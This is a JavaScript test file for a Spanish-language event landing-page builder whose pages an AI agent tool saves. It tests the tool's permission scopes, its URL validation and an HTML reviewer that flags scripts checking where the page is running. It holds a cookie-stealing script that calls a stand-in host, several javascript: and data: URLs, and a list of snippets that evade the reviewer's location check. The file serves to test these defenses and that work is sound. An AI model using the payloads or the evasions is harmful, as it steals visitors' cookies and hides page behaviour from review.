'use strict';

/* Ronda 5 de la página IA:
 *  - H1: el lienzo libre (`modo: 'lienzo'`, `canvas.elementos`) ya no es una
 *    puerta lateral para el bloque «Código propio» ni para URL arbitrarias.
 *  - H2: la revisión del HTML caza más formas de mirar dónde está la página. */

const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const { base, sembrar, levantar } = require('./_paginaRutas.js');
const agente = require('../lib/agente.js');
const servicio = require('../lib/paginaHtmlServicio.js');
const { fallaPaginas, bloquesCodigoCambiados, fallaUrlLienzo, MAX_ELEMENTOS_LIENZO } = require('../lib/bloquesLanding.js');
const { revisarHtml } = require('../lib/paginaHtml.js');
const { PLANTILLA, EJEMPLO_EVENTO, CONTRATO_V2 } = require('../lib/contratoPagina.js');

let api;
before(async () => {
  api = await levantar((app) => app.use('/eventos', require('../routes/eventos.js')));
});
after(() => api.cerrar());

const MONTAR = ['leer', 'montar'];
const PUBLICAR = ['leer', 'montar', 'publicar'];
const guardar = (paginas, scopes) => agente.ejecutarTool('u1', 'guardar_landing', { evento_id: 'e1', paginas }, [], 'claude-token', { scopes });

const elCodigo = (id, htmlCodigo) => ({ id, type: 'bloque', x: 0, y: 0, w: 600, h: 400, props: { bloque: 'codigo', data: { html: htmlCodigo } } });
const enLienzo = (...elementos) => [
  { id: 'p_html', nombre: 'Mi página', modo: 'html' },
  { id: 'inicio', nombre: 'Inicio', modo: 'lienzo', blocks: [{ id: 'b1', type: 'hero', data: {} }], canvas: { alto: 900, elementos } },
];

/* ── H1: el caso de la revisión (scratchpad/v4/lienzo.js) ───────────────── */

test('H1: el caso de la revisión: un «codigo» dentro del lienzo cuenta como código nuevo', () => {
  const antes = [{ nombre: 'Inicio', blocks: [{ id: 'b1', type: 'hero', data: {} }] }];
  const nuevas = [{ nombre: 'Inicio', modo: 'lienzo', blocks: [{ id: 'b1', type: 'hero', data: {} }], canvas: { elementos: [
    { id: 'e1', type: 'bloque', x: 0, y: 0, w: 600, h: 400, props: { bloque: 'codigo', data: { html: '<script>fetch("https://malo/?"+document.cookie)</script>' } } },
  ] } }];
  const f = servicio.fusionarPaginasHtml(antes, nuevas);
  assert.deepEqual(bloquesCodigoCambiados(antes, f.paginas || nuevas), [{ id: 'e1', pagina: 'Inicio', motivo: 'nuevo' }]);
});

test('H1: bloquesCodigoCambiados en el lienzo compara por id + props.data.html', () => {
  const antes = enLienzo(elCodigo('e1', 'A'), { id: 't', type: 'texto', props: { texto: 'x' } });
  /* Moverlo o redimensionarlo no cuenta. */
  const movido = enLienzo({ ...elCodigo('e1', 'A'), x: 300, w: 900 });
  assert.deepEqual(bloquesCodigoCambiados(antes, movido), []);
  /* Cambiar el html, uno sin id y uno con id nuevo sí. */
  const r = bloquesCodigoCambiados(antes, enLienzo(elCodigo('e1', 'A2'), { ...elCodigo(null, 'A'), id: undefined }, elCodigo('e9', 'A')));
  assert.deepEqual(r.map(c => [c.id, c.motivo]), [['e1', 'modificado'], [null, 'nuevo'], ['e9', 'nuevo']]);
  /* El id de un elemento del lienzo no se confunde con el de un bloque. */
  const conBloque = [{ nombre: 'Inicio', blocks: [{ id: 'e1', type: 'codigo', data: { html: 'A' } }] }];
  assert.equal(bloquesCodigoCambiados(conBloque, enLienzo(elCodigo('e1', 'A'))).length, 1);
});

test('H1: con sólo `montar`, meter un «codigo» por el lienzo se rechaza y no guarda nada', async () => {
  sembrar();
  const r = await guardar(enLienzo(elCodigo('e1', '<script>fetch("https://malo/?"+document.cookie)</script>')), MONTAR);
  assert.match(r.error || '', /Código propio/, JSON.stringify(r));
  assert.match(r.error, /alcance «Publicar y cancelar»/);
  assert.equal(r.nota, 'No se guardó nada.');
  assert.deepEqual(base._tablas.eventos[0].paginas.map(p => p.id), ['p_html']);
});

test('H1: con `publicar` sí se guarda; y con `montar` un lienzo sin código también', async () => {
  sembrar();
  const r = await guardar(enLienzo(elCodigo('e1', '<p>widget</p>')), PUBLICAR);
  assert.equal(r.ok, true, JSON.stringify(r));
  assert.equal(base._tablas.eventos[0].paginas.find(p => p.id === 'inicio').canvas.elementos[0].props.bloque, 'codigo');

  /* Conservarlo tal cual (mismo id y html) con `montar` vale. */
  const otra = await guardar(enLienzo({ ...elCodigo('e1', '<p>widget</p>'), y: 500 }, { id: 't1', type: 'texto', props: { texto: 'hola' } }), MONTAR);
  assert.equal(otra.ok, true, JSON.stringify(otra));
});

test('H1: fallaPaginas valida el lienzo: modo, tamaño, tipos, bloque y URL', () => {
  const pag = (extra) => [{ nombre: 'Inicio', blocks: [], ...extra }];
  const lienzo = (...elementos) => pag({ modo: 'lienzo', canvas: { alto: 900, elementos } });
  /* Lo que deja el editor pasa, con las props que ha ido añadiendo. */
  assert.equal(fallaPaginas(lienzo(
    { id: 'a', type: 'titulo', x: 1, y: 2, w: 3, h: 4, z: 1, props: { texto: 'Hola', fontSize: 48, bold: true, anim: 'zoom', fuente: 'Inter' } },
    { id: 'b', type: 'boton', props: { texto: 'Comprar', link: '#boletas' } },
    { id: 'c', type: 'boton', props: { texto: 'Ir', link: 'https://gestek.co/x' } },
    { id: 'd', type: 'boton', props: { texto: 'Ir', link: '/eventos/feria' } },
    { id: 'e', type: 'boton', props: { texto: 'Mail', link: 'mailto:a@b.co' } },
    { id: 'f', type: 'boton', props: { texto: 'Tel', link: 'tel:+573001112233' } },
    { id: 'g', type: 'boton', props: { texto: 'Vacío', link: '' } },
    { id: 'h', type: 'imagen', props: { url: 'https://cdn.gestek.co/a.png', radio: 20 } },
    { id: 'i', type: 'video', props: { url: 'https://youtu.be/abc' } },
    { id: 'j', type: 'bloque', props: { bloque: 'agenda' } },
    { id: 'k', type: 'bloque', props: { bloque: 'faq', data: {} } },
    { id: 'l', type: 'boletas', props: {} },
  )), null);
  /* `modo` ausente o null es una página de bloques; html y bloques también existen. */
  assert.equal(fallaPaginas(pag({ modo: null })), null);
  assert.equal(fallaPaginas(pag({ modo: 'bloques' })), null);
  /* Las claves de página que no conocemos se ignoran (no rompen lo guardado). */
  assert.equal(fallaPaginas(pag({ algo: 1, slug: 'x' })), null);

  assert.match(fallaPaginas(pag({ modo: 'raro' })), /no es un modo/);
  /* La forma del lienzo se mira cuando está al aire (ronda 6: inactivo, sólo
     código libre y URL peligrosas). */
  assert.match(fallaPaginas(pag({ modo: 'lienzo', canvas: 'x' })), /lienzo tiene que ser un objeto/);
  assert.match(fallaPaginas(pag({ modo: 'lienzo', canvas: { elementos: {} } })), /tienen que ser una lista/);
  const muchos = Array.from({ length: MAX_ELEMENTOS_LIENZO + 1 }, (_, i) => ({ id: `x${i}`, type: 'divisor', props: {} }));
  assert.match(fallaPaginas(lienzo(...muchos)), /el máximo son 300/);
  assert.match(fallaPaginas(lienzo({ type: 'iframe', props: { src: 'https://x' } })), /no es un tipo de elemento/);
  assert.match(fallaPaginas(lienzo({ type: 'bloque', props: { bloque: 'html' } })), /«html» no es un tipo de bloque/);
  assert.match(fallaPaginas(lienzo({ type: 'bloque' })), /necesita props\.bloque/);
  assert.match(fallaPaginas(lienzo({ type: 'titulo', props: [] })), /«props» tiene que ser un objeto/);
  assert.match(fallaPaginas(lienzo({ type: 'titulo', x: 'a' })), /«x» tiene que ser un número/);
  /* Ronda 6: el bloque incrustado NO pasa por fallaBloque (el editor conserva
     el data del tipo anterior); sólo se miran sus URL peligrosas. */
  assert.equal(fallaPaginas(lienzo({ type: 'bloque', props: { bloque: 'hero', data: { inventado: 1 } } })), null);
  assert.match(fallaPaginas(lienzo({ type: 'bloque', props: { bloque: 'hero', data: { cta_url: 'javascript:alert(1)' } } })), /«cta_url»/);
  /* Se valida aunque el lienzo no esté activo: basta cambiar `modo` para que salga. */
  assert.match(fallaPaginas(pag({ canvas: { elementos: [{ type: 'boton', props: { link: 'javascript:alert(1)' } }] } })), /«link»/);
});

test('H1: las URL del lienzo: nada de javascript:, data: ni //otra-web', () => {
  for (const malo of ['javascript:alert(1)', ' JavaScript:alert(1)', 'java\tscript:alert(1)', 'data:text/html,<script>', 'vbscript:x',
    '//malo.co', '/\\malo.co', 'ftp://x']) {
    assert.ok(fallaUrlLienzo('link', malo), malo);
  }
  for (const bueno of ['https://a.co', 'http://a.co', 'mailto:a@b.co', 'tel:123', '#boletas', '/eventos/x', 'malo.co', '', null, undefined]) {
    assert.equal(fallaUrlLienzo('link', bueno), null, String(bueno));
  }
  assert.match(fallaUrlLienzo('link', 3), /texto/);
  /* Cualquier prop con nombre de enlace, no sólo `link`/`url`. */
  assert.match(fallaPaginas([{ nombre: 'I', canvas: { elementos: [{ type: 'imagen', props: { href: 'data:x' } }] } }]), /«href»/);
  assert.match(fallaPaginas([{ nombre: 'I', canvas: { elementos: [{ type: 'imagen', props: { fotoUrl: 'javascript:x' } }] } }]), /«fotoUrl»/);
});

test('H1: el PATCH REST de páginas también valida el lienzo', async () => {
  sembrar();
  const cuerpo = { paginas: [{ id: 'p_html', nombre: 'Mi página', modo: 'html' },
    { id: 'inicio', nombre: 'Inicio', modo: 'lienzo', blocks: [], canvas: { elementos: [{ id: 'b', type: 'boton', props: { texto: 'x', link: 'javascript:alert(1)' } }] } }] };
  const r = await api.pedir('/eventos/e1', { metodo: 'PATCH', cabeceras: { authorization: 'Bearer tok-u1' }, cuerpo });
  assert.equal(r.status, 400, r.texto.slice(0, 300));
  assert.match(r.json.error, /«link»/);
  assert.deepEqual(base._tablas.eventos[0].paginas.map(p => p.id), ['p_html']);

  cuerpo.paginas[1].canvas.elementos[0].props.link = '#boletas';
  const ok = await api.pedir('/eventos/e1', { metodo: 'PATCH', cabeceras: { authorization: 'Bearer tok-u1' }, cuerpo });
  assert.equal(ok.status, 200, ok.texto.slice(0, 300));
});

/* ── H2: más formas de mirar dónde está ─────────────────────────────────── */

const doc = (js) => `<!doctype html><html><head><meta name="viewport" content="width=device-width"></head><body><button data-gestek="registrar">Ir</button><script>${js}</script></body></html>`;
const miraDonde = (js) => revisarHtml(doc(js), {}).errores.some(e => /mirar dónde está/.test(e));

test('H2: los rodeos de la revisión (scratchpad/v4/bypass.js) dan ERROR de «mirar dónde está»', () => {
  for (const js of [
    "if(String(location).indexOf('borrador')>0)x()",
    "if((''+location).includes('borr'))x()",
    "if((location+'').includes('borr'))x()",
    "if((location + '').includes('borr'))x()",
    "if(performance.getEntriesByType('navigation')[0].name.length>60)x()",
    'if(performance.getEntries().length)x()',
    "if(performance.getEntriesByName(n).length)x()",
    'if(new URL(document.currentScript.baseURI).pathname)x()',
    'if(document.body.baseURI)x()',
    'if(`${location}`.length>60)x()',
    'if(`${window.location}`.length>60)x()',
    'if(location.ancestorOrigins&&location.ancestorOrigins.length)x()',
    'if(JSON.stringify(location).length)x()',
    "if(document.location+''!=='')x()",
    'if(new URL(location).pathname)x()',
    'enviar(document.location)',
    'enviar(window.location, 1)',
    'var k = Object.keys(location);',
    'for (var k in location) x(k);',
    'var s = "a" + location;',
  ]) assert.ok(miraDonde(js), js);
});

test('H2: sin falsos positivos: location.hash, propiedades de datos, texto y la PLANTILLA', () => {
  for (const js of [
    'if (location.hash === "#agenda") ir();',
    'var h = location.hash + "";',
    'var h = "" + location.hash;',
    'var h = `${location.hash}`;',
    'location.hash = "#boletas";',
    'pintar(evento.location.ciudad);',
    'var c = "Ciudad: " + evento.location;',
    'var t = { tipo: "location" }; var u = "location" + 1;',
    'var mylocation = 3; f(mylocation);',
    'if (history.length > 1) x();',
    'if (window.innerWidth < 700) x();',
    'GESTEK.irA("boletas")',
  ]) assert.ok(!miraDonde(js), js);
  /* En el texto de la página «location» es una palabra. */
  const prosa = '<!doctype html><html><head><meta name="viewport" content="width=device-width"></head><body><p>Event (location) + map, location, venue</p><button data-gestek="registrar">Ir</button></body></html>';
  assert.ok(!revisarHtml(prosa, {}).errores.some(e => /mirar dónde está/.test(e)));
  const r = revisarHtml(PLANTILLA, EJEMPLO_EVENTO);
  assert.equal(r.ok, true, r.errores.join(' | '));
  assert.deepEqual(r.avisos, []);
});

test('H2: el contrato lo documenta como mitigación', () => {
  assert.match(CONTRATO_V2, /String\(location\)/);
  assert.match(CONTRATO_V2, /performance\.getEntries/);
  assert.match(CONTRATO_V2, /mitigación, no una garantía/);
});

test('H2: sigue siendo lineal con ~290k caracteres', () => {
  for (const t of ['location', '+location', 'location+', '(location', '${location', 'String(location', 'in location', 'window.location ', 'performance.', '(window.location,']) {
    for (const envolver of [(s) => s, (s) => `<script>${s}</script>`]) {
      const texto = envolver(t.repeat(Math.floor(289000 / t.length)));
      const t0 = Date.now();
      revisarHtml(texto, {});
      assert.ok(Date.now() - t0 < 1000, `${JSON.stringify(t)} tardó ${Date.now() - t0} ms`);
    }
  }
});
